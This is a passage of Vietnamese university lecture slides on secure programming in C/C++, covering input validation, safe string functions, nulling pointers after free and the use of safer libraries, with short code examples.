Điều kiện truy cập bộ nhớ - Ví dụ
102
- Ví dụ: Xác định các điều kiện truy cập bộ nhớ void displayArr(int a[], int n)
{
for(int i = 0; i < n; i += 1){
printf(“%d”, a[i]);}
}
101
102


![is-lec-b07 trang 51](../assets/is-lec-b07/p0051.webp)


## Trang 52 — Các nguyên tắc lập trình an toàn
<a id="p52"></a>

52
Các nguyên tắc lập trình an toàn
- Không tin cậy những thứ mà không do bạn tạo ra
- Người dùng chỉ là những kẻ ngốc nghếch
- Hàm gọi (Caller) = Người dùng
- Hạn chế cho kẻ khác tiếp cận những gì quan trọng. Ví dụ:
thành phần bên trong của một cấu trúc/đối tượng
- Ngôn ngữ OOP: nguyên lý đóng gói
- Ngôn ngữ non-OOP: sử dụng token
- Không bao giờ nói “không bao giờ”
- Sau đây sẽ đề cập đến một số quy tắc trong C/C++
- Về chủ đề lập trình an toàn, tham khảo tại đây:
https://wiki.sei.cmu.edu/confluence/display/seccode/SEI+C
ERT+Coding+Standards
103
Kiểm tra mọi dữ liệu đầu vào
- Các giá trị do người dùng nhập
- File được mở
- Các gói tin nhận được từ mạng
- Các dữ liệu thu nhận từ thiết bị cảm biến (Ví dụ:
QR code, âm thanh, hình ảnh,…)
- Thư viện của bên thứ 3
- Mã nguồn được cập nhật
- Khác…
104
103
104


![is-lec-b07 trang 52](../assets/is-lec-b07/p0052.webp)


## Trang 53 — Sử dụng các hàm xử lý xâu an toàn
<a id="p53"></a>

53
Sử dụng các hàm xử lý xâu an toàn
- Sử dụng các hàm xử lý xâu an toàn thay cho các hàm thông dụng
- strcat, strncat → strlcat
- strcpy, strncpy → strlcpy
- gets → fgets, fprintf
- Luôn đảm bảo xâu được kết thúc bằng ‘\0’
- Nếu có thể, hãy sử dụng các thư viện an toàn hơn
- Ví dụ: std::string trong C++
105
Sử dụng con trỏ một cách an toàn
- Hiểu biết về các toán tử con trỏ: +, -, sizeof
- Cần xóa con trỏ về NULL sau khi giải phóng bộ nhớ
106
int x = 5;
int *p = (int *)malloc(sizeof(int));
free(p);
p = NULL;
int **q = (int **)malloc(sizeof(int*));
*q = &x;
*p = 5; //Crash → OK
**q = 3;
105
106


![is-lec-b07 trang 53](../assets/is-lec-b07/p0053.webp)


## Trang 54 — Sử dụng các thư viện an toàn hơn
<a id="p54"></a>

54
Sử dụng các thư viện an toàn hơn
- Nên sử dụng chuẩn C/C++11 thay cho các chuẩn cũ
- Sử dụng std::string trong C++ để xử lý xâu
- Truyền dữ liệu qua mạng: sử dụng Google
Protocol Buffers hoặc Apache Thrift
107
Bài giảng có sử dụng hình ảnh và ví dụ từ các khóa học:
- Computer Security, Berkeley University
- Computer and Network Security, Maryland
University
108
107
108


![is-lec-b07 trang 54](../assets/is-lec-b07/p0054.webp)
